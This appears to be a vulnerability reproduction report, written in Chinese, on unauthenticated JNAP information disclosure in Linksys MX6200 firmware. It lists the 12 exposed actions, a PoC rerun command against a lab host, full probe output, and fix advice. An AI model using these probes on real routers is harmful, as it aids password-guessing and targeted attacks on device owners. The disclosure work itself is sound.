# 12 个 JNAP 信息类 action 未认证返回 OK：WAN/认证状态/设备模式等状态泄露

**复现结果：PASS**

| 项目 | 值 |
|---|---|
| 漏洞编号 | VULN-jnap-unauth-info |
| 目标软件 | Linksys MX6200 (Velop Pro 6E) 固件 1.0.14.216738 |
| 实验镜像 | mx6200:1.0.14.216738（sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86） |
| 严重性（CVSS 3.1） | 5.3（`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`） |
| PoC | poc/VULN-jnap-unauth-info.py |
| 证据 | evidence/VULN-jnap-unauth-info.pcap（186 帧，sha256 783bffab01d9448c3bfaa9c30e2386649c0141f01a61f851a62becafb28f91a5） |
| 本次 nonce | RV-459d8a0ce36b7c80 |
| 复现日期 | 2026-12-19（UTC） |
| 验证方式 | repro-verify.sh 重跑 PoC 并校验 PCAP 含本次 nonce |

## 结论

JNAP 中有一组未标注认证需求的信息类 action，未授权请求直接返回 OK。实测以下 12 个全部返回 OK：`core/GetAdminPasswordAuthStatus`、`core/GetAdminPasswordHint`、`core/GetDeviceInfo`、`core/GetUnsecuredWiFiWarning`、`nodes/setup/GetAutoConfigurationSettings`、`nodes/setup/IsAdminPasswordSetByUser`、`nodes/smartmode/GetDeviceMode`、`ownednetwork/IsOwnedNetwork`、`router/GetWANExternal`、`router/GetWANStatus`、`router/GetWANStatus3`、`ui/GetRemoteSetting`。对照 `nodes/setup/GetSimpleWiFiSettings` 未授权返回 `_ErrorUnauthorized`。

## 根因

JNAP action 表按模块返回 `{action -> handler}`，认证要求由模块/action 声明。`core_server.lua`、`setup_server.lua`、`router_server.lua`、`ownednetwork_server.lua`、`smartmode_server.lua`、`ui_server.lua` 中这些只读 action 未加认证约束。调用方无需任何凭据即可获得：

- `router/GetWANExternal` → `PublicWanIPv4: 48.47.144.128`（实验箱取到的是容器网关注入的 WAN 地址）
- `router/GetWANStatus` / `GetWANStatus3` → 支持的 WAN 类型与连接状态
- `core/GetAdminPasswordAuthStatus` → `attemptsRemaining`（管理员口令尝试剩余次数）
- `core/GetAdminPasswordHint` → `passwordHint`
- `nodes/setup/IsAdminPasswordSetByUser` → 是否仍在使用默认口令
- `nodes/smartmode/GetDeviceMode` → `Master/Slave/Unconfigured`
- `ownednetwork/IsOwnedNetwork`、`nodes/setup/GetAutoConfigurationSettings`、`ui/GetRemoteSetting`、`core/GetUnsecuredWiFiWarning` 等状态位。

注意：实验箱未初始化 `GetDeviceInfo` 的 syscfg 字段（manufacturer/model/serial 等为空），真实设备上这些字段应由设备配置填充（未在真机验证）。

## 前置条件

无需凭据；JNAP 明文 :80 或 TLS :443。

## 对照与触发

- 对照：未授权 `nodes/setup/GetSimpleWiFiSettings` → `_ErrorUnauthorized`。
- 触发：依次对 12 个 action 发未授权 JNAP 请求，全部 HTTP 200 `result=OK`（逐一响应见下）。
- 关键字段：`router/GetWANExternal` 返回 `PublicWanIPv4=48.47.144.128`；`core/GetAdminPasswordAuthStatus` 返回 `attemptsRemaining=4`；`nodes/smartmode/GetDeviceMode` 返回 `Master`；`ui/GetRemoteSetting` 返回 `isEnabled=true`。

## 影响

未授权方可枚举设备状态（WAN 连接类型/状态、外部 IPv4、管理员口令尝试计数、口令提示是否存在、是否默认口令、设备智能模式、是否已加入 owned network、远程 UI 开关等），为后续口令猜测、针对性攻击和社会工程提供情报；并暴露设备处于可被利用状态（默认口令未改、Master 模式等）。

## 证据与绑定

- PCAP：`evidence/VULN-jnap-unauth-info.pcap`，sha256 `783bffab01d9448c3bfaa9c30e2386649c0141f01a61f851a62becafb28f91a5`，186 帧，抓包接口 `lo0`，BPF 过滤 `tcp port 56910 or tcp port 56911`。
- 抓包窗口（UTC）：2026-12-19T04:39:54Z → 2026-12-19T04:39:57Z。
- 本次 nonce：`RV-459d8a0ce36b7c80`。PoC 把 `REPRO_NONCE` 以 `X-Repro-Nonce` 请求头带进明文 HTTP 请求（HTTPS 端口上的请求被 TLS 加密，故 HTTPS PoC 另向明文 HTTP 端口发一次带 nonce 的 JNAP 请求作为绑定载体）；PCAP 原始字节中可检出该 nonce。
- 复跑命令（在同一实验网关上）：

```bash
REPRO_NONCE=RV-459d8a0ce36b7c80 python3 poc/VULN-jnap-unauth-info.py --target http://127.0.0.1:56910
```
- 校验命令：`repro-verify.sh poc/VULN-jnap-unauth-info.py --target http://127.0.0.1:56910 --cve VULN-jnap-unauth-info --pcap evidence/VULN-jnap-unauth-info.pcap --nonce RV-459d8a0ce36b7c80 --report REPORT-VULN-jnap-unauth-info.md --update-manifest`（本报告撰写时已执行）。

## PoC 实测输出

```text
target=http://127.0.0.1:56910 host=127.0.0.1 http=56910 nonce=RV-459d8a0ce36b7c80
[PASS] control: auth-required GetSimpleWiFiSettings without credentials -> _ErrorUnauthorized: result=_ErrorUnauthorized
  core/GetAdminPasswordAuthStatus: result=OK body='{\n"result": "OK",\n"output": {\n"attemptsRemaining": 4\n}\n}'
  core/GetAdminPasswordHint: result=OK body='{\n"result": "OK",\n"output": {\n"passwordHint": ""\n}\n}'
  core/GetDeviceInfo: result=OK body='{\n"result": "OK",\n"output": {\n"manufacturer": "",\n"modelNumber": "",\n"hardwareVersion": "",\n"description": "",'
  core/GetUnsecuredWiFiWarning: result=OK body='{\n"result": "OK",\n"output": {\n"enabled": true\n}\n}'
  nodes/setup/GetAutoConfigurationSettings: result=OK body='{\n"result": "OK",\n"output": {\n"isAutoConfigurationSupported": false\n}\n}'
  nodes/setup/IsAdminPasswordSetByUser: result=OK body='{\n"result": "OK",\n"output": {\n"isAdminPasswordSetByUser": false\n}\n}'
  nodes/smartmode/GetDeviceMode: result=OK body='{\n"result": "OK",\n"output": {\n"mode": "Master"\n}\n}'
  ownednetwork/IsOwnedNetwork: result=OK body='{\n"result": "OK",\n"output": {\n"isOwnedNetwork": false\n}\n}'
  router/GetWANExternal: result=OK body='{\n"result": "OK",\n"output": {\n"PublicWanIPv4": "48.47.144.128"\n}\n}'
  router/GetWANStatus: result=OK body='{\n"result": "OK",\n"output": {\n"supportedWANTypes": [\n"DHCP",\n"Static",\n"PPPoE",\n"PPTP",\n"L2TP",\n"Bridge"\n],\n"i'
  router/GetWANStatus3: result=OK body='{\n"result": "OK",\n"output": {\n"supportedWANTypes": [\n"DHCP",\n"Static",\n"PPPoE",\n"PPTP",\n"L2TP",\n"Bridge"\n],\n"s'
  ui/GetRemoteSetting: result=OK body='{\n"result": "OK",\n"output": {\n"isEnabled": true\n}\n}'
[PASS] 12 unauthenticated JNAP actions answered OK (state/config disclosure): 12/12 ok; sample: { "result": "OK", "output": { "supportedWANTypes": [ "DHCP", "Static", "PPPoE", 
[PASS] disclosed device identity (GetDeviceInfo OK): { "result": "OK", "output": { "manufacturer": "", "modelNumber": "", "hardwareVersion": "", "description": "", "serialNu
[PASS] disclosed admin password auth status (GetAdminPasswordAuthStatus OK): { "result": "OK", "output": { "attemptsRemaining": 4 } }
REPRO_VERDICT: PASS 12/12 unauthenticated JNAP actions returned OK (GetDeviceInfo/GetWANStatus/GetWANStatus3/GetAdminPasswordAuthStatus etc.); auth-required GetSimpleWiFiSettings -> _ErrorUnauthorized
```

## 边界与未验证部分

- repro-verify 重跑（同一 nonce）时 `core/GetAdminPasswordAuthStatus` 返回 `attemptsRemaining=3`（抓包那次为 4，期间 `VULN-admin-auth-oracle` 消耗了一次尝试）；12 个 action 仍全部 OK。
- 实验箱的 `GetDeviceInfo` 字段为空（syscfg 未预置），因此「设备序列号/型号泄露」在真机上的严重性未验证。
- 只列举了本轮探测到的 12 个 action；未穷举 JNAP 全量 action 表（静态表与动态探测结果一致）。
- 未测这些 action 是否还有其他隐藏参数/回显。

## 修复建议

- 对信息类 action 按最小必要原则做认证分级：口令相关状态（attemptsRemaining/passwordHint/IsAdminPasswordSetByUser）、WAN 状态与远程设置需要管理员认证。
- 若本地 onboarding 需要未授权的部分 action，应限制为尚未配置设备或一次性 token。
